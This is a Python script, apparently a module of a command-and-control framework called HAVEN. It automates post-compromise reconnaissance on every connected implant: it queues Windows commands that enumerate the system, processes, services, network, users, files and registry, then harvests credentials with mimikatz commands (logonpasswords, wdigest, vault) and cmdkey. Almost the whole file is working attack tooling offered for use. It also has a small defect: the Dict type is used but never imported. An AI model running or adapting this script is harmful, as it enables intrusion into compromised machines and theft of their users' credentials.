#!/usr/bin/env python3
"""
HAVEN ULTIMATE — Auto-Recon Script
Automatically runs reconnaissance on all connected implants

Description: Performs automated reconnaissance on all active implants
Author: HAVEN C2 Framework
Version: 1.0
"""

import time
import json
import sys
import os

# Add parent directory to path
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.server import manager, db, CONFIG
from modules.post.credential import CredentialHarvester
from modules.post.process import ProcessManager
from modules.post.file import FileManager
from modules.post.service import ServiceManager
from modules.post.registry import RegistryManager


class AutoRecon:
    """
    Automated reconnaissance on all active implants
    
    Methods:
    - System information gathering
    - Process enumeration
    - Service enumeration
    - Network enumeration
    - User enumeration
    - File system enumeration
    - Registry enumeration
    - Credential harvesting
    """
    
    def __init__(self):
        self.results = {}
        self.start_time = time.time()
        self.implants_processed = 0
        self.errors = []
    
    def run(self, implant_id: str = None, tasks: bool = True):
        """
        Run auto-recon on implants
        
        Args:
            implant_id: Specific implant ID (None = all)
            tasks: Use task system (True) or execute directly (False)
        """
        print("[*] Starting auto-recon...")
        
        if implant_id:
            implants = [manager.get(implant_id)]
            if not implants[0]:
                print(f"[-] Implant {implant_id} not found")
                return
        else:
            implants = manager.list()
        
        print(f"[*] Found {len(implants)} implants to recon")
        
        for implant in implants:
            if not implant or implant.get("status") != "active":
                continue
            
            print(f"\n[+] Recon on {implant.get('hostname', 'unknown')} ({implant.get('id', 'unknown')[:8]})")
            self._recon_implant(implant, tasks)
            self.implants_processed += 1
        
        self._print_summary()
    
    def _recon_implant(self, implant: Dict, tasks: bool):
        """Recon a single implant"""
        implant_id = implant.get("id")
        results = {
            "implant": implant,
            "system": {},
            "processes": {},
            "services": {},
            "network": {},
            "users": {},
            "files": {},
            "registry": {},
            "credentials": {}
        }
        
        # System information
        print("  [*] Gathering system information...")
        results["system"] = self._get_system_info(implant_id, tasks)
        
        # Process enumeration
        print("  [*] Enumerating processes...")
        results["processes"] = self._get_processes(implant_id, tasks)
        
        # Service enumeration
        print("  [*] Enumerating services...")
        results["services"] = self._get_services(implant_id, tasks)
        
        # Network enumeration
        print("  [*] Enumerating network...")
        results["network"] = self._get_network(implant_id, tasks)
        
        # User enumeration
        print("  [*] Enumerating users...")
        results["users"] = self._get_users(implant_id, tasks)
        
        # File system enumeration
        print("  [*] Enumerating file system...")
        results["files"] = self._get_files(implant_id, tasks)
        
        # Registry enumeration (Windows only)
        if implant.get("platform", "").lower() == "windows":
            print("  [*] Enumerating registry...")
            results["registry"] = self._get_registry(implant_id, tasks)
        
        # Credential harvesting
        print("  [*] Harvesting credentials...")
        results["credentials"] = self._get_credentials(implant_id, tasks)
        
        self.results[implant_id] = results
    
    def _get_system_info(self, implant_id: str, tasks: bool) -> Dict:
        """Get system information"""
        commands = [
            "systeminfo",
            "hostname",
            "whoami",
            "ver",
            "wmic os get caption,version,csname,lastbootuptime",
            "wmic cpu get name,numberofcores,numberoflogicalprocessors",
            "wmic memorychip get capacity,speed",
            "wmic diskdrive get model,size",
            "ipconfig /all",
            "route print",
            "netstat -an"
        ]
        
        results = {}
        for cmd in commands:
            if tasks:
                task_id = manager.add_task(implant_id, cmd)
                if task_id:
                    # Wait for result (simplified)
                    time.sleep(0.5)
                    result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                    if result and result[0][0]:
                        results[cmd] = result[0][0][:1000]  # Truncate for display
            else:
                # Direct execution would require sending commands synchronously
                results[cmd] = "Direct execution not implemented in this script"
        
        return results
    
    def _get_processes(self, implant_id: str, tasks: bool) -> Dict:
        """Get process list"""
        commands = [
            "tasklist /v",
            "wmic process get name,processid,parentprocessid,threadcount,handles,workingmodulesize",
            "wmic process where name='lsass.exe' get processid"
        ]
        
        results = {}
        for cmd in commands:
            if tasks:
                task_id = manager.add_task(implant_id, cmd)
                if task_id:
                    time.sleep(0.5)
                    result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                    if result and result[0][0]:
                        results[cmd] = result[0][0][:1000]
            else:
                results[cmd] = "Direct execution not implemented"
        
        return results
    
    def _get_services(self, implant_id: str, tasks: bool) -> Dict:
        """Get service list"""
        commands = [
            "sc query state= all",
            "wmic service get name,displayname,state,startmode,startname,pathname",
            "wmic service where state='running' get name,displayname"
        ]
        
        results = {}
        for cmd in commands:
            if tasks:
                task_id = manager.add_task(implant_id, cmd)
                if task_id:
                    time.sleep(0.5)
                    result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                    if result and result[0][0]:
                        results[cmd] = result[0][0][:1000]
            else:
                results[cmd] = "Direct execution not implemented"
        
        return results
    
    def _get_network(self, implant_id: str, tasks: bool) -> Dict:
        """Get network information"""
        commands = [
            "ipconfig /all",
            "route print",
            "netstat -an",
            "arp -a",
            "nslookup localhost",
            "ping -n 1 8.8.8.8",
            "tracert -h 5 8.8.8.8",
            "net view",
            "net share"
        ]
        
        results = {}
        for cmd in commands:
            if tasks:
                task_id = manager.add_task(implant_id, cmd)
                if task_id:
                    time.sleep(0.5)
                    result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                    if result and result[0][0]:
                        results[cmd] = result[0][0][:1000]
            else:
                results[cmd] = "Direct execution not implemented"
        
        return results
    
    def _get_users(self, implant_id: str, tasks: bool) -> Dict:
        """Get user information"""
        commands = [
            "net user",
            "net localgroup administrators",
            "wmic useraccount get name,domain,status,sid,localaccount",
            "whoami /all",
            "net group /domain 2>nul || echo Not domain joined"
        ]
        
        results = {}
        for cmd in commands:
            if tasks:
                task_id = manager.add_task(implant_id, cmd)
                if task_id:
                    time.sleep(0.5)
                    result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                    if result and result[0][0]:
                        results[cmd] = result[0][0][:1000]
            else:
                results[cmd] = "Direct execution not implemented"
        
        return results
    
    def _get_files(self, implant_id: str, tasks: bool) -> Dict:
        """Get file system information"""
        commands = [
            "dir C:\\",
            "dir C:\\Windows\\System32\\drivers\\etc\\hosts",
            "dir C:\\Users\\%USERNAME%\\Desktop",
            "dir C:\\Users\\%USERNAME%\\Documents",
            "dir C:\\Users\\%USERNAME%\\Downloads",
            "dir C:\\ProgramData",
            "dir C:\\Program Files",
            "dir C:\\Program Files (x86)",
            "dir C:\\Windows\\Temp",
            "dir %TEMP%"
        ]
        
        results = {}
        for cmd in commands:
            if tasks:
                task_id = manager.add_task(implant_id, cmd)
                if task_id:
                    time.sleep(0.5)
                    result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                    if result and result[0][0]:
                        results[cmd] = result[0][0][:1000]
            else:
                results[cmd] = "Direct execution not implemented"
        
        return results
    
    def _get_registry(self, implant_id: str, tasks: bool) -> Dict:
        """Get registry information"""
        commands = [
            "reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            "reg query HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa",
            "reg query HKLM\\SYSTEM\\CurrentControlSet\\Services",
            "reg query HKEY_CLASSES_ROOT\\CLSID"
        ]
        
        results = {}
        for cmd in commands:
            if tasks:
                task_id = manager.add_task(implant_id, cmd)
                if task_id:
                    time.sleep(0.5)
                    result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                    if result and result[0][0]:
                        results[cmd] = result[0][0][:1000]
            else:
                results[cmd] = "Direct execution not implemented"
        
        return results
    
    def _get_credentials(self, implant_id: str, tasks: bool) -> Dict:
        """Harvest credentials"""
        results = {}
        
        # Check if implant is Windows
        implant = manager.get(implant_id)
        if implant and implant.get("platform", "").lower() == "windows":
            commands = [
                "mimikatz.exe sekurlsa::logonpasswords exit",
                "mimikatz.exe sekurlsa::wdigest exit",
                "mimikatz.exe vault::list exit",
                "cmdkey /list",
                "wmic useraccount get name,domain,passwordchangeable,passwordexpires,status"
            ]
            
            for cmd in commands:
                if tasks:
                    task_id = manager.add_task(implant_id, cmd)
                    if task_id:
                        time.sleep(1)
                        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                        if result and result[0][0]:
                            results[cmd] = result[0][0][:1000]
                else:
                    results[cmd] = "Direct execution not implemented"
        
        return results
    
    def _print_summary(self):
        """Print recon summary"""
        elapsed = time.time() - self.start_time
        print("\n" + "=" * 60)
        print("  AUTO-RECON SUMMARY")
        print("=" * 60)
        print(f"  Implants processed: {self.implants_processed}")
        print(f"  Time elapsed: {elapsed:.2f} seconds")
        print(f"  Errors: {len(self.errors)}")
        
        if self.errors:
            print("\n  Errors:")
            for err in self.errors:
                print(f"    - {err}")
        
        print("\n  Results saved to: auto_recon_results.json")
        self._save_results()
        print("=" * 60)
    
    def _save_results(self):
        """Save results to file"""
        with open("auto_recon_results.json", "w") as f:
            json.dump(self.results, f, indent=2, default=str)


def main():
    """Main entry point"""
    import argparse
    
    parser = argparse.ArgumentParser(description="HAVEN Auto-Recon Script")
    parser.add_argument("--implant", help="Specific implant ID to recon")
    parser.add_argument("--tasks", action="store_true", default=True,
                       help="Use task system (default: True)")
    parser.add_argument("--direct", action="store_true",
                       help="Execute directly (bypass task system)")
    
    args = parser.parse_args()
    
    recon = AutoRecon()
    recon.run(
        implant_id=args.implant,
        tasks=not args.direct
    )


if __name__ == "__main__":
    main()
